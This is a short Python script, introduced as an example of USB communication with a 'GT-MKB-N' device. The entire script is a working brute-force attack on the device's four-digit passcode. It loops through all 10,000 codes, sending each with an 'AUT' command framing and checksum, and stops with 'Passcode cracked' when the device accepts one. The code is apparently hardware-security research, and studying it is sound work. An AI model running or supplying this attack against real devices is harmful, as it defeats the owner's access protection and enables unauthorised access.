Example of interface with the GT-MKB-N over USB.

```python
import usb
backend = usb.backend.libusb1.get_backend(find_library=lambda x: "C:\\Users\\xssfox\\Downloads\\libusb-1.0.29\\VS20\22\\MS64\\dll\\libusb-1.0.dll")
usb_devices = usb.core.find(backend=backend, find_all=True)
dev = usb.core.find(idVendor=0x2d6a, idProduct=0x0101)
dev.set_configuration()
cfg = dev.get_active_configuration()
intf = cfg[(0,0)]

WRITE_ENDPOINT=0x1
READ_ENDPOINT=0x82

HEADER = b'\x02'
CMD = b"AUT*" # technically the CMD is just "AUT"
TAIL = b'\x03'

for x in range(0,10000):
    if x % 20 == 0:
        print(f"Up to  {str(x).zfill(4)}")
    # send something
    payload = HEADER + CMD + str(x).zfill(4).encode() + TAIL 
    checksum = sum(list(payload))%256

    ret = dev.write(WRITE_ENDPOINT,
              payload + checksum.to_bytes(), 500
              )
    # check
    response = ''.join([chr(x) for x in dev.read(READ_ENDPOINT,10,500)[1:-2]])
    if response == 'EOK':
        print(f"Passcode cracked. Is: {str(x).zfill(4)}")
        break
    if response != 'NOT':
        print(f"Didn't get NOT for {str(x).zfill(4)}")

```